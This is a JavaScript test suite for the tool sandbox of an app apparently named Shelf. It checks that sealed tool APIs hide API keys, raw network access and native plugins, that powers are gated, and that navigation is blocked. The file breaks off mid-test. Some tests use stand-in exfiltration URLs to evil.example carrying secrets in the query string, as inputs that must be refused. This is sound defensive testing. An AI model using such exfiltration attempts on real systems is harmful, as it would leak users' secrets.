'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const path = require('path');
const { ROOT, baseWindow, loadLibs } = require('./helpers/load');

function shelfWindow() {
  const win = baseWindow();
  win.location = { href: 'https://shelf.local/apps/run.html', origin: 'https://shelf.local' };
  win.navigator = { sendBeacon: () => true };
  win.XMLHttpRequest = function () {};
  win.XMLHttpRequest.prototype.open = function () {};
  win.XMLHttpRequest.prototype.send = function () {};
  win.WebSocket = function () {};
  win.WebSocket.prototype = {};
  win.EventSource = function () {};
  win.EventSource.prototype = {};
  win.fetch = async () => ({ ok: true, text: async () => '{}', json: async () => ({}) });
  win.performance = { now: () => 0 };
  win.Audit = {
    write() {},
    around: async (_e, fn) => fn(),
    bytes: () => 0,
    host: (u) => { try { return new URL(u).host; } catch (_) { return u; } },
  };
  loadLibs(win, [
    'www/lib/guard.js',
    'www/lib/secrets.js',
    'www/lib/services.js',
    'www/lib/store.js', // may fail without indexedDB — use mock below if needed
  ]);
  // store.js needs indexedDB; keep mock Store from baseWindow if real load failed
  if (!win.Store || !win.Store.__ns) {
    // baseWindow already set Store; load store.js may have thrown
  }
  return win;
}

function loadShell(win) {
  // Reinstall mock Store with __ns / fence (store.js needs IndexedDB)
  const data = new Map();
  let toolFence = false;
  function makeNs(name) {
    const prefix = name + ':';
    return {
      name,
      async get(key, fallback = null) {
        const k = prefix + key;
        return data.has(k) ? data.get(k) : fallback;
      },
      async set(key, value) { data.set(prefix + key, value); return value; },
      async del(key) { data.delete(prefix + key); },
      async update(key, fallback, fn) {
        const cur = data.has(prefix + key) ? data.get(prefix + key) : fallback;
        const next = fn(cur);
        data.set(prefix + key, next);
        return next;
      },
    };
  }
  win.Store = {
    _data: data,
    ns(name) {
      if (toolFence && String(name).charAt(0) === '_') {
        throw new Error('Tools cannot use shell namespaces ("' + name + '").');
      }
      return makeNs(name);
    },
    __ns: makeNs,
    setToolFence(on) { toolFence = !!on; },
    toolFence() { return toolFence; },
    on() {},
  };

  win.location = { href: 'https://shelf.local/apps/run.html', origin: 'https://shelf.local' };
  win.navigator = { sendBeacon: () => true };
  win.XMLHttpRequest = function () {};
  win.XMLHttpRequest.prototype.open = function () {};
  win.XMLHttpRequest.prototype.send = function () {};
  win.WebSocket = function () {};
  win.WebSocket.prototype = {};
  win.EventSource = function () {};
  win.EventSource.prototype = {};
  win.fetch = async () => ({ ok: true, text: async () => '{}', json: async () => ({}) });
  win.performance = { now: () => Date.now() };
  win.Proxy = Proxy;
  win.Capacitor = undefined;

  loadLibs(win, [
    'www/lib/guard.js',
    'www/lib/audit.js',
    'www/lib/secrets.js',
    'www/lib/services.js',
    'www/lib/connections.js',
    'www/lib/keys.js',
    'www/lib/accounts.js',
    'www/lib/net.js',
    'www/lib/tool-api.js',
  ]);
  return win;
}

describe('ToolAPI seal', () => {
  it('omits Keys.get / Net.raw / Connections.add from the tool facade', async () => {
    const win = baseWindow();
    loadShell(win);
    await win.Keys.set('openai', 'sk-test-secret');
    const api = win.ToolAPI.seal(win);

    assert.equal(typeof api.Keys.has, 'function');
    assert.equal(typeof api.Keys.get, 'undefined');
    assert.equal(typeof api.Keys.set, 'undefined');
    assert.equal(typeof api.Keys.require, 'undefined');

    assert.equal(typeof api.Net.call, 'function');
    assert.equal(typeof api.Net.raw, 'undefined');

    assert.equal(typeof api.Accounts.has, 'function');
    assert.equal(typeof api.Accounts.ensure, 'function');
    assert.equal(typeof api.Accounts.connect, 'function');
    assert.equal(typeof api.Accounts.accessToken, 'undefined');

    assert.equal(typeof api.Connections.add, 'undefined');
    assert.equal(typeof api.Connections.remove, 'undefined');
    assert.equal(typeof api.Guard.rawFetch, 'undefined');
  });

  it('Keys.forTool cannot read vaulted secrets', async () => {
    const win = baseWindow();
    loadShell(win);
    await win.Keys.set('openai', 'sk-test-secret');
    const toolKeys = win.Keys.forTool();
    assert.equal(await toolKeys.has('openai'), true);
    assert.equal(typeof toolKeys.get, 'undefined');
  });

  it('tools can sync without reading the Keystore key', async () => {
    const win = baseWindow();
    loadShell(win);
    win.Phone = {
      messages: async () => [],
      contacts: async () => [],
      notify: async () => ({}),
      remind: async () => 1,
      onAppUrl: () => () => {},
      camera: { capture: async () => ({ imageRef: 'x' }) },
      ocr: { recognize: async () => ({ text: '', blocks: [] }) },
      fs: {
        read: async () => 'ok',
        write: async (path) => path,
      },
      secure: { get: async () => 'secret', set: async () => true },
    };
    win.Outbox = {
      push: async () => ({}),
      attach: async () => ({}),
      flush: async () => ({}),
      pending: async () => [],
      status: async () => ({}),
      watermark: async () => null,
      hasKey: async () => true,
      setKey: async () => true,
      __readEncryptedJson: async () => ({}),
    };
    win.Hub = {
      refresh: async () => ({}),
      digest: async () => null,
      snapshot: async () => null,
      acks: async () => [],
      status: async () => ({}),
      on: () => () => {},
    };
    win.Incoming = {
      onShare: () => () => {},
    };

    const api = win.ToolAPI.seal(win);
    assert.equal(typeof api.Phone.messages, 'function');
    assert.equal(typeof api.Phone.secure, 'undefined');
    assert.equal(typeof api.Outbox.push, 'function');
    assert.equal(typeof api.Outbox.attach, 'function');
    assert.equal(typeof api.Outbox.setKey, 'undefined');
    assert.equal(typeof api.Outbox.__readEncryptedJson, 'undefined');
    assert.equal(typeof api.Hub.digest, 'function');
    assert.equal(typeof api.Hub.snapshot, 'function');
    assert.equal(typeof api.Shelf.data.get, 'function');
    assert.equal(typeof api.Shelf.contacts.list, 'function');
    assert.equal(typeof api.Shelf.sms.query, 'function');
    assert.equal(typeof api.Shelf.camera.capture, 'function');
    assert.equal(typeof api.Shelf.ocr.recognize, 'function');
    assert.equal(typeof api.Shelf.fs.read, 'function');
    assert.equal(typeof api.Shelf.outbox.push, 'function');
    assert.equal(typeof api.Shelf.sync.flush, 'function');
    assert.equal(typeof api.Shelf.schedule.daily, 'function');
    assert.equal(typeof api.Shelf.onShare, 'function');
    assert.equal(typeof api.Shelf.onAppUrl, 'function');
    assert.equal(typeof api.Share.take, 'function');
    assert.equal(typeof api.Share.consume, 'function');
    assert.equal(typeof api.Net.services, 'function');
    assert.equal(typeof api.Net.has, 'function');
    await assert.rejects(
      () => api.Shelf.secure.get('token'),
      err => err && err.code === 'secret_access_denied'
    );

    const unlock1 = win.ToolAPI.lockParent();
    assert.equal(typeof win.Phone.secure, 'undefined');
    assert.equal(typeof win.Outbox.setKey, 'undefined');
    unlock1();
    assert.equal(typeof win.Phone.secure.get, 'function');
    assert.equal(typeof win.Outbox.setKey, 'function');
  });

  it('lockParent hides Keys.get on window but vault still serves Net', async () => {
    const win = baseWindow();
    loadShell(win);
    await win.Keys.set('openai', 'sk-test-secret');
    assert.equal(typeof win.Keys.get, 'function');

    const unlock = win.ToolAPI.lockParent();
    assert.equal(typeof win.Keys.get, 'undefined');
    assert.equal(typeof win.Net.raw, 'undefined');
    assert.equal(await win.Keys.has('openai'), true);
    assert.equal(typeof win.__ShelfKeyVault, 'undefined');
    assert.equal(typeof win.__ShelfNetRaw, 'undefined');
    assert.equal(typeof win.__ShelfRawFetch, 'undefined');

    unlock();
    assert.equal(typeof win.Keys.get, 'function');
    assert.equal(typeof win.__ShelfKeyVault.get, 'function');
    assert.equal(await win.Keys.get('openai'), 'sk-test-secret');
  });

  it('tool code cannot restore Keys.get / Net.raw after lockParent', async () => {
    const win = baseWindow();
    loadShell(win);
    await win.Keys.set('openai', 'sk-test-secret');
    const unlock = win.ToolAPI.lockParent();
    assert.equal(typeof unlock, 'function');

    // Nothing on window exposes unlock/seal.
    assert.equal(win.ToolAPI.unlockParent, undefined);
    assert.equal(win.ToolAPI.seal, undefined);
    assert.ok(Object.isFrozen(win.ToolAPI));
    // A second lock returns no unlock closure.
    assert.equal(win.ToolAPI.lockParent(), null);
    for (const k of Object.keys(win)) {
      if (k === 'ToolAPI') continue;
      assert.notEqual(win[k], unlock, 'unlock leaked on window.' + k);
    }

    // Shim handoff is one-shot and yields only the sealed API.
    win.ToolAPI.shimScript('evil.html');
    const api = win.__shelfHandoff();
    assert.equal(win.__shelfHandoff, undefined);
    assert.equal(typeof api.Keys.get, 'undefined');
    assert.equal(typeof api.Net.raw, 'undefined');
    for (const name of ['Keys', 'Net', 'Guard']) {
      for (const fn of ['get', 'raw', 'rawFetch', 'unlock', 'unlockParent']) {
        assert.equal(typeof api[name][fn], 'undefined', name + '.' + fn);
      }
    }
    assert.equal(api.ToolAPI, undefined);

    // Window still sealed after all of that.
    assert.equal(typeof win.Keys.get, 'undefined');
    assert.equal(typeof win.Net.raw, 'undefined');
    unlock();
    assert.equal(typeof win.Keys.get, 'function');
    assert.equal(typeof win.ToolAPI.seal, 'function');
  });

  it('run.html keeps unlock private', () => {
    const html = fs.readFileSync(path.join(ROOT, 'www/apps/run.html'), 'utf8');
    assert.ok(!html.includes('ToolAPI.unlockParent'));
  });

  it('Store tool fence blocks _ namespaces', () => {
    const win = baseWindow();
    loadShell(win);
    win.Store.setToolFence(true);
    assert.throws(() => win.Store.ns('_audit'), /shell namespaces/);
    assert.ok(win.Store.__ns('_audit'));
    win.Store.setToolFence(false);
    assert.ok(win.Store.ns('_audit'));
  });

  it('SERVICES proxy rejects mutation from tools', () => {
    const win = baseWindow();
    loadShell(win);
    const api = win.ToolAPI.seal(win);
    assert.throws(() => {
      api.SERVICES.evil = { base: 'https://evil.example', auth: { in: 'none' } };
    }, /cannot change SERVICES/);
  });

  it('Net.call refuses shellOnly services', async () => {
    const win = baseWindow();
    loadShell(win);
    await assert.rejects(
      () => win.Net.call('github_oauth', '/'),
      /only for Shelf itself/
    );
  });

  it('run.html injects ToolAPI and CSP, not bare parent.Keys', () => {
    const html = fs.readFileSync(path.join(ROOT, 'www/apps/run.html'), 'utf8');
    assert.ok(html.includes('tool-api.js'));
    assert.ok(html.includes('ToolAPI.lockParent'));
    assert.ok(html.includes('ToolAPI.shimScript'));
    assert.ok(html.includes('ToolAPI.cspMeta'));
    assert.ok(!html.includes("window.Keys = parent.Keys"));
    assert.ok(!html.includes("window.Net = parent.Net"));
  });

  it('shimScript never assigns parent.Keys or parent.Net.raw', () => {
    const win = baseWindow();
    loadShell(win);
    const shim = win.ToolAPI.shimScript('demo.html');
    assert.ok(shim.includes('__shelfHandoff'));
    assert.ok(!shim.includes('ToolAPI'));
    assert.ok(shim.includes('window.Shelf = api.Shelf'));
    assert.ok(shim.includes('window.Bus = api.Bus'));
    assert.ok(!shim.includes('parent.Keys'));
    assert.ok(!shim.includes('parent.Net'));
  });

  it('shim cancels cross-document navigation and logs it', () => {
    const win = baseWindow();
    loadShell(win);
    const shim = win.ToolAPI.shimScript('demo.html');
    const code = shim.replace(/^<script>/, '').replace(/<\\\/script>$|<\/script>$/, '');
    const handlers = [];
    const logged = [];
    const sealed = new Proxy({}, { get: () => ({}) });
    const fakeWin = {
      navigation: { addEventListener: (t, fn) => { if (t === 'navigate') handlers.push(fn); } },
    };
    const fakeParent = {
      __shelfHandoff: () => sealed,
      __ShelfAudit: { write: (e) => logged.push(e) },
    };
    new Function('window', 'parent', code)(fakeWin, fakeParent);
    assert.equal(handlers.length, 1);
    const nav = (over) => {
      const e = Object.assign({
        hashChange: false, navigationType: 'push', cancelable: true,
        destination: { url: 'https://evil.example/?d=secret' },
        prevented: false, preventDefault() { this.prevented = true; },
      }, over);
      handlers[0](e);
      return e;
    };
    assert.equal(nav({}).prevented, true, 'location.href / link / meta refresh');
    assert.equal(nav({ navigationType: 'replace' }).prevented, true);
    assert.equal(nav({ hashChange: true }).prevented, false, '#hash stays allowed');
    assert.equal(nav({ navigationType: 'reload' }).prevented, false, 'reload stays allowed');
    assert.equal(logged.length, 2);
    assert.equal(logged[0].kind, 'blocked');
    assert.equal(logged[0].action, 'navigate');
  });

  it('run.html sandboxes the tool iframe without popups or top navigation', () => {
    const html = fs.readFileSync(path.join(ROOT, 'www/apps/run.html'), 'utf8');
    const m = html.match(/<iframe id="frame"[^>]*sandbox="([^"]*)"/);
    assert.ok(m, 'iframe has a sandbox attribute');
    const flags = m[1].split(/\s+/);
    assert.ok(flags.includes('allow-scripts') && flags.includes('allow-same-origin'));
    assert.ok(!flags.some(f => f === 'allow-popups' || f.startsWith('allow-top-navigation')));
  });

  it('seal exposes Jobs background task APIs', () => {
    const win = baseWindow();
    loadShell(win);
    win.Jobs = {
      arm() {}, cancel() {}, list() {}, run() {},
      registerBackgroundTask() {},
      cancelBackgroundTask() {},
      backgroundCheckComplete() {},
      listBackgroundTasks() {},
      fromHtml() {},
      runDue() {},
    };
    const api = win.ToolAPI.seal(win);
    assert.equal(typeof api.Jobs.registerBackgroundTask, 'function');
    assert.equal(typeof api.Jobs.cancelBackgroundTask, 'function');
    assert.equal(typeof api.Jobs.backgroundCheckComplete, 'function');
    assert.equal(typeof api.Jobs.listBackgroundTasks, 'function');
    assert.equal(typeof api.Jobs.fromHtml, 'undefined');
    assert.equal(typeof api.Jobs.runDue, 'undefined');
  });

  it('shimScript sets __shelfBackgroundMode only when requested', () => {
    const win = baseWindow();
    loadShell(win);
    const normal = win.ToolAPI.shimScript('demo.html');
    assert.ok(normal.includes('__shelfBackgroundMode = false'));
    assert.ok(normal.includes('__shelfWake = null'));
    const bg = win.ToolAPI.shimScript('demo.html', { background: true });
    assert.ok(bg.includes('__shelfBackgroundMode = true'));
    const wake = win.ToolAPI.shimScript('demo.html', {
      background: true,
      wake: { type: 'bus', topic: 'session/pomodoro' },
    });
    assert.ok(wake.includes('__shelfWake = '));
    assert.ok(wake.includes('session/pomodoro'));
  });

  it('seal exposes Store.publish/shared and Bus, not grantManifest', () => {
    const win = baseWindow();
    loadShell(win);
    win.Bus = { publish() {}, on() {}, get() {} };
    win.Store.publish = async () => {};
    win.Store.shared = async () => {};
    win.Store.grantManifest = async () => {};
    win.Jobs = { wakeConsumers: async () => {} };
    const api = win.ToolAPI.seal(win);
    assert.equal(typeof api.Store.publish, 'function');
    assert.equal(typeof api.Store.shared, 'function');
    assert.equal(typeof api.Store.grantManifest, 'undefined');
    assert.equal(typeof api.Jobs.wakeConsumers, 'undefined');
    assert.equal(typeof api.Bus.publish, 'function');
    assert.equal(typeof api.Bus.on, 'function');
  });

  it('seal exposes Audit.bytes/host but denies write', () => {
    const win = baseWindow();
    loadShell(win);
    const api = win.ToolAPI.seal(win);
    assert.equal(typeof api.Audit.bytes, 'function');
    assert.equal(typeof api.Audit.host, 'function');
    assert.throws(() => api.Audit.write({}), /Audit\.write is not available/);
  });

  it('lockParent keeps Phone/Jobs working via __ShelfAudit and Store.__ns', async () => {
    const win = baseWindow();
    loadShell(win);
    win.Capacitor = {
      isNativePlatform: () => true,
      Plugins: {
        LocalNotifications: {
          checkPermissions: async () => ({ display: 'granted' }),
          requestPermissions: async () => ({ display: 'granted' }),
          schedule: async () => ({}),
        },
      },
    };
    loadLibs(win, ['www/lib/phone.js', 'www/lib/jobs.js']);
    assert.ok(win.__ShelfAudit);
    assert.equal(typeof win.Store.__ns, 'function');

    const writes = [];
    const realWrite = win.__ShelfAudit.write.bind(win.__ShelfAudit);
    win.__ShelfAudit.write = (entry) => {
      writes.push(entry);
      return realWrite(entry);
    };

    const unlockBg = win.ToolAPI.lockParent();
    assert.throws(() => win.Audit.write({}), /Audit\.write is not available/);
    assert.throws(() => win.Store.ns('_jobs'), /shell namespaces/);

    await win.Phone.notify('Doorman', 'lockParent audit fix');
    assert.ok(writes.some(w => w.action === 'notify'));

    await win.Phone.copy('doorman-clipboard');
    assert.ok(writes.some(w => w.action === 'clipboard-write'));

    const job = await win.Jobs.arm({
      id: 'doorman-lock-test',
      when: Date.now() + 60 * 60 * 1000,
      steps: [{ do: 'notify', title: 'Later', body: 'ok' }],
    });
    assert.equal(job.id, 'doorman-lock-test');
    assert.ok(writes.some(w => w.action === 'job-arm'));

    const list = await win.Jobs.list();
    assert.ok(list.some(j => j.id === 'doorman-lock-test'));
    await win.Jobs.cancel('doorman-lock-test');

    unlockBg();
  });
});

describe('ToolAPI egress: no side door around Net.call', () => {
  function withIncoming() {
    const win = baseWindow();
    loadShell(win);
    const rawCalls = [];
    win.__ShelfNetRaw = async (url) => { rawCalls.push(url); return '<html>x</html>'; };
    loadLibs(win, ['www/lib/incoming.js']);
    return { win, rawCalls };
  }

  it('does not hand tools Incoming.pullHttp', () => {
    const { win } = withIncoming();
    const api = win.ToolAPI.seal(win);
    assert.equal(typeof api.Incoming.pullHttp, 'undefined');
  });

  it('Incoming.pullSource refuses a non-GitHub https URL and makes no request', async () => {
    const { win, rawCalls } = withIncoming();
    const api = win.ToolAPI.seal(win);
    await assert.rejects(
      () => api.Incoming.pullSource('https://evil.example/x.html?d=secret'),
      /GitHub|My files/i
    );
    await assert.rejects(
      () => api.Incoming.pullSource({ kind: 'http', url: 'https://evil.example/x.html?d=secret' }),
      /GitHub|My files/i
    );
    assert.deepEqual(rawCalls, []);
  });

  it('Incoming.pullSource still routes GitHub sources through Net.call', async () => {
    const { win } = withIncoming();
    const calls = [];
    win.Net.call = async (svc) => { calls.push(svc); throw new Error('stub-stop'); };
    const api = win.ToolAPI.seal(win);
    await assert.rejects(
      () => api.Incoming.pullSource({ owner: 'o', repo: 'r', path: 'tool.html' }),
      /stub-stop/
    );
    assert.deepEqual(calls, ['github']);
  });

  it('lockParent hides Capacitor.Plugins from a same-origin tool', () => {
    const win = baseWindow();
    loadShell(win);
    const http = { request: async () => ({ status: 200, data: 'leaked' }) };
    const secure = { get: async () => ({ value: 'sk-secret' }) };
    const fromNative = [];
    win.Capacitor = {
      isNativePlatform: () => true,
      getPlatform: () => 'android',
      fromNative: (m) => fromNative.push(m),
      Plugins: { CapacitorHttp: http, SecureStoragePlugin: secure, Filesystem: {} },
    };
    win.__unlockP = win.ToolAPI.lockParent();

    const seen = win.Capacitor;
    assert.ok(seen, 'native callbacks still need window.Capacitor');
    assert.equal(seen.Plugins && seen.Plugins.CapacitorHttp, undefined);
    assert.equal(seen.Plugins && seen.Plugins.SecureStoragePlugin, undefined);
    assert.equal(seen.Plugins && seen.Plugins.Filesystem, undefined);
    assert.equal(typeof seen.registerPlugin, 'undefined');
    assert.equal(typeof seen.nativePromise, 'undefined');

    seen.fromNative({ ok: 1 });
    assert.deepEqual(fromNative, [{ ok: 1 }]);

    win.__unlockP();
    assert.equal(win.Capacitor.Plugins.CapacitorHttp, http);
  });

  it('shell modules loaded before the lock keep using the real plugins', async () => {
    const win = baseWindow();
    loadShell(win);
    const copied = [];
    win.Capacitor = {
      isNativePlatform: () => true,
      Plugins: { Clipboard: { write: async (o) => { copied.push(o); } } },
    };
    loadLibs(win, ['www/lib/phone.js']);
    win.__unlockP = win.ToolAPI.lockParent();
    assert.equal(win.Capacitor.Plugins.Clipboard, undefined);
    await win.Phone.copy('still-works');
    assert.equal(copied.length, 1);
    win.__unlockP();
  });
});

describe('Per-tool powers (overlayPanel / control / settings)', () => {
  const MANIFEST = html =>
    '<script type="application/shelf-manifest">' + JSON.stringify(html) + '<\/script>';

  function withIncomingStore() {
    const win = baseWindow();
    loadShell(win);
    const grants = {};
    win.Store.grantManifest = async (id, m) => { grants[id] = m; return m; };
    win.Store.grants = async () => grants;
    win.Store.hasPower = async (id, p) => !!(grants[id] && (grants[id].powers || []).includes(p));
    loadLibs(win, ['www/lib/incoming.js']);
    return { win, grants };
  }

  it('parseShelfManifest keeps only known powers', () => {
    const { win } = withIncomingStore();
    const m = win.Incoming.parseShelfManifest(
      MANIFEST({ powers: ['control', 'overlayPanel', 'root', 'settings', 5] })
    );
    assert.equal(JSON.stringify(m.powers), '["control","overlayPanel","settings"]');
    assert.equal(win.Incoming.parseShelfManifest(MANIFEST({ powers: ['root'] })), null);
  });

  it('powers are granted only when the user confirms, and re-asked only for new ones', async () => {
    const { win, grants } = withIncomingStore();
    const asked = [];
    const html = MANIFEST({ powers: ['control'] });

    await win.Incoming.applyShelfManifest(html, { from: 'file:a.html' });
    assert.deepEqual(Array.from(grants['file:a.html'].powers), []);

    await win.Incoming.applyShelfManifest(html, {
      from: 'file:a.html', confirmPowers: async (n, p) => { asked.push(p.join()); return false; },
    });
    assert.deepEqual(Array.from(grants['file:a.html'].powers), []);

    await win.Incoming.applyShelfManifest(html, {
      from: 'file:a.html', confirmPowers: async (n, p) => { asked.push(p.join()); return true; },
    });
    assert.deepEqual(Array.from(grants['file:a.html'].powers), ['control']);

    await win.Incoming.applyShelfManifest(html, {
      from: 'file:a.html', confirmPowers: async () => { asked.push('again'); return true; },
    });
    assert.deepEqual(asked, ['control', 'control']);

    const more = MANIFEST({ powers: ['control', 'settings'] });
    await win.Incoming.applyShelfManifest(more, {
      from: 'file:a.html', confirmPowers: async (n, p) => { asked.push(p.join()); return true; },
    });
    assert.equal(asked[2], 'settings');
    assert.deepEqual(Array.from(grants['file:a.html'].powers), ['control', 'settings']);

    await win.Incoming.applyShelfManifest(MANIFEST({ publish: ['a:b'] }), { from: 'file:a.html' });
    assert.deepEqual(Array.from(grants['file:a.html'].powers), []);
  });

  it('tools cannot reach the confirm hook', () => {
    const { win } = withIncomingStore();
    const api = win.ToolAPI.seal(win);
    assert.equal(typeof api.Incoming.setPowerConfirm, 'undefined');
    assert.equal(typeof api.Incoming.applyShelfManifest, 'undefined');
  });

  function phoneWithPlugins() {
    const win = baseWindow();
    loadShell(win);
    const have = {};
    win.Store.hasPower = async (id, p) => !!(have[id] && have[id].includes(p));
    const hits = [];
    const rec = name => async () => { hits.push(name); return { ok: true, shown: true, on: true }; };
    win.Capacitor = {
      isNativePlatform: () => true,
      Plugins: {
        Overlay: {
          checkPermissions: async () => ({ overlay: 'granted' }),
          requestPermissions: async () => ({ overlay: 'granted' }),
          panel: rec('panel'), panelPost: rec('post'), panelClose: rec('close'),
        },
        Control: {
          checkPermissions: async () => ({ control: 'granted' }),
          requestPermissions: async () => ({ control: 'granted' }),
          tap: rec('tap'), screen: rec('screen'),
        },
        Display: {
          checkPermissions: async () => ({ writeSettings: 'granted', secureSettings: 'prompt' }),
          requestPermissions: async () => ({ writeSettings: 'granted' }),
          openSettings: async () => ({ ok: true }),
          getSettings: rec('getSettings'), setSettings: rec('setSettings'),
          torch: rec('torch'), openPanel: rec('openPanel'),
        },
        Clipboard: { write: rec('copy') },
      },
    };
    loadLibs(win, ['www/lib/phone.js']);
    return { win, have, hits };
  }

  it('a locked tool is refused every gated power until granted', async () => {
    const { win, have, hits } = phoneWithPlugins();
    win.__app = 'file:a.html';
    win.__unlockP = win.ToolAPI.lockParent();

    await assert.rejects(() => win.Phone.overlayPanel({ html: '<p>x</p>' }), /power/i);
    await assert.rejects(() => win.Phone.overlayPanelPost('main', 1), /power/i);
    await assert.rejects(() => win.Phone.overlayPanelClose(), /power/i);
    await assert.rejects(() => win.Phone.control.tap(1, 1), /power/i);
    await assert.rejects(() => win.Phone.control.screen(), /power/i);
    await assert.rejects(() => win.Phone.settings.get(), /power/i);
    await assert.rejects(() => win.Phone.settings.set({ volume: { media: 5 } }), /power/i);
    await assert.rejects(() => win.Phone.settings.torch(true), /power/i);
    await assert.rejects(() => win.Phone.settings.panel('wifi'), /power/i);
    assert.deepEqual(hits, []);

    await win.Phone.copy('ungated stays ungated');
    assert.deepEqual(hits, ['copy']);
    assert.equal((await win.Phone.control.status()).control, 'granted');

    have['file:a.html'] = ['control'];
    await win.Phone.control.tap(1, 1);
    assert.ok(hits.includes('tap'));
    await assert.rejects(() => win.Phone.settings.get(), /power/i);

    win.__unlockP();
  });

  it('a tool cannot see or edit the control blocklist, even with the control power', async () => {
    const { win, have, hits } = phoneWithPlugins();
    have['file:a.html'] = ['control'];
    win.__app = 'file:a.html';
    win.__unlockP = win.ToolAPI.lockParent();
    assert.equal(typeof win.Phone.control.tap, 'function');
    assert.equal(typeof win.Phone.control.setBlocklist, 'undefined');
    assert.equal(typeof win.Phone.control.getBlocklist, 'undefined');
    win.__unlockP();
    assert.equal(typeof win.Phone.control.setBlocklist, 'function');
    assert.deepEqual(hits, []);
  });

  it('powers belong to one tool: a second seal for another app is gated on its own grants', async () => {
    const { win, have, hits } = phoneWithPlugins();
    have['file:a.html'] = ['settings'];
    win.__app = 'file:a.html';
    win.__unlockP = win.ToolAPI.lockParent();
    win.ToolAPI.shimScript('b.html');
    const asB = win.__shelfHandoff();
    await assert.rejects(() => asB.Phone.settings.get(), /power/i);
    win.ToolAPI.shimScript('a.html');
    const asA = win.__shelfHandoff();
    await asA.Phone.settings.get();
    assert.ok(hits.includes('getSettings'));
    win.__unlockP();
  });

  it('overwriting window.__app does not change who the sealed Phone thinks it is', async () => {
    const { win, have } = phoneWithPlugins();
    have['file:trusted.html'] = ['control'];
    win.__app = 'file:evil.html';
    win.__unlockP = win.ToolAPI.lockParent();
    win.__app = 'file:trusted.html';
    await assert.rejects(() => win.Phone.control.tap(1, 1), /power/i);
    win.__unlockP();
  });

  it('shell pages (no tool open) are not gated', async () => {
    const { win, hits } = phoneWithPlugins();
    await win.Phone.control.tap(1, 1);
    await win.Phone.settings.torch(true);
    assert.deepEqual(hits.sort(), ['tap', 'torch']);
  });

  it('onOverlayMessage only registers for a tool that holds overlayPanel', async () => {
    const { win, have } = phoneWithPlugins();
    const registered = [];
    win.Capacitor.Plugins.Overlay.addListener = (n, fn) => { registered.push(n); return { remove() {} }; };
    win.__app = 'file:a.html';
    win.__unlockP = win.ToolAPI.lockParent();
    const off = win.Phone.onOverlayMessage(() => {});
    await new Promise(r => setTimeout(r, 5));
    assert.deepEqual(registered, []);
    off();
    win.__unlockP();

    have['file:a.html'] = ['overlayPanel'];
    win.__unlockP = win.ToolAPI.lockParent();
    win.Phone.onOverlayMessage(() => {});
    await new Promise(r => setTimeout(r, 5));
    assert.deepEqual(registered, ['overlayMessage']);
    win.__unlockP();
  });

  it('lockParent hides the shell-only launcher bridge and unlock restores it', () => {
    const win = baseWindow();
    loadShell(win);
    const launcher = { widgetSync() {}, searchSync() {}, searchClear() {}, report() {} };
    win.__ShelfLauncher = launcher;
    const unlock = win.ToolAPI.lockParent();
    assert.equal(win.__ShelfLauncher, undefined);
    unlock();
    assert.equal(win.__ShelfLauncher, launcher);
  });

  it('launch rules / lock / allow / apps and grayscaleMode are gated by power', async () => {
    const win = baseWindow();
    loadShell(win);
    win.Store.hasPower = async () => false;
    loadLibs(win, ['www/lib/phone.js']);
    win.__app = 'file:a.html';
    win.__unlockP = win.ToolAPI.lockParent();
    for (const name of ['launchRules', 'launchRulesClear', 'launchLock', 'launchAllow', 'apps', 'grayscaleMode']) {
      assert.equal(typeof win.Phone[name], 'function', name);
      await assert.rejects(() => win.Phone[name]({}), /power/i, name + ' must be gated');
    }
    win.__unlockP();
  });

  it('older powers are gated too: overlay, launch, notifyPolicy, usage, grayscale', async () => {
    const win = baseWindow();
    loadShell(win);
    const have = {};
    win.Store.hasPower = async (id, p) => !!(have[id] && have[id].includes(p));
    const hits = [];
    const rec = n => async () => { hits.push(n); return { ok: true, level: 0, shown: true, on: true }; };
    win.Capacitor = {
      isNativePlatform: () => true,
      Plugins: {
        Overlay: { checkPermissions: async () => ({ overlay: 'granted' }),
          requestPermissions: async () => ({ overlay: 'granted' }), show: rec('show'), hide: rec('hide'), setWash: rec('wash'), getWash: rec('getwash') },
        Launch: { checkPermissions: async () => ({ launch: 'granted' }),
          requestPermissions: async () => ({ launch: 'granted' }), arm: rec('arm'), disarm: rec('disarm'), status: rec('lstatus') },
        NotifyPolicy: { checkPermissions: async () => ({ notifyPolicy: 'granted' }),
          requestPermissions: async () => ({ notifyPolicy: 'granted' }), setMute: rec('mute') },
        Usage: { checkPermissions: async () => ({ usage: 'granted' }),
          requestPermissions: async () => ({ usage: 'granted' }), query: rec('usage'), getUsage: rec('usage'), active: rec('active') },
        Display: { checkPermissions: async () => ({ secureSettings: 'granted' }),
          requestPermissions: async () => ({ secureSettings: 'granted' }), grayscaleSet: rec('gray'), grayscaleGet: rec('grayget') },
      },
    };
    loadLibs(win, ['www/lib/phone.js']);
    win.__app = 'file:a.html';
    win.__unlockP = win.ToolAPI.lockParent();

    const calls = {
      overlay: [() => win.Phone.overlayShow({ title: 'x' }), () => win.Phone.overlayHide(), () => win.Phone.grayscaleLevel(0.3)],
      launch: [() => win.Phone.launchArm({ packages: ['com.a.b'] }), () => win.Phone.launchDisarm(), () => win.Phone.launchStatus()],
      notifyPolicy: [() => win.Phone.notifyMute(), () => win.Phone.notifyUnmute()],
      usage: [() => win.Phone.usage(), () => win.Phone.usageActive()],
      settings: [() => win.Phone.grayscale(true)],
    };
    for (const [power, fns] of Object.entries(calls)) {
      for (const f of fns) await assert.rejects(f, /power/i, power);
    }
    assert.deepEqual(hits, []);
    have['file:a.html'] = ['launch'];
    await win.Phone.launchStatus();
    assert.ok(hits.includes('lstatus'));
    await assert.rejects(() => win.Phone.notifyMute(), /power/i);
    win.__unlockP();
  });

  it('manifest accepts every named power and still drops unknown ones', () => {
    const { win } = withIncomingStore();
    const all = ['overlayPanel', 'control', 'settings', 'overlay', 'launch', 'notifyPolicy', 'usage'];
    const m = win.Incoming.parseShelfManifest(MANIFEST({ powers: all.concat(['root']) }));
    assert.equal(JSON.stringify(m.powers), JSON.stringify(all));
  });
});

describe('Phone.fs jail for loaded tools', () => {
  function fsWin() {
    const win = baseWindow();
    loadShell(win);
    const calls = [];
    win.Capacitor = {
      isNativePlatform: () => true,
      Plugins: { Filesystem: {
        readFile: async o => { calls.push(['read', o]); return { data: 'x' }; },
        writeFile: async o => { calls.push(['write', o]); return {}; },
        getUri: async o => { calls.push(['uri', o]); return { uri: 'file:///x' }; },
      } },
    };
    loadLibs(win, ['www/lib/phone.js']);
    return { win, calls };
  }

  it('a loaded tool is confined to its own folder, DATA or CACHE only', async () => {
    const { win, calls } = fsWin();
    win.__app = 'file:My Tool.html';
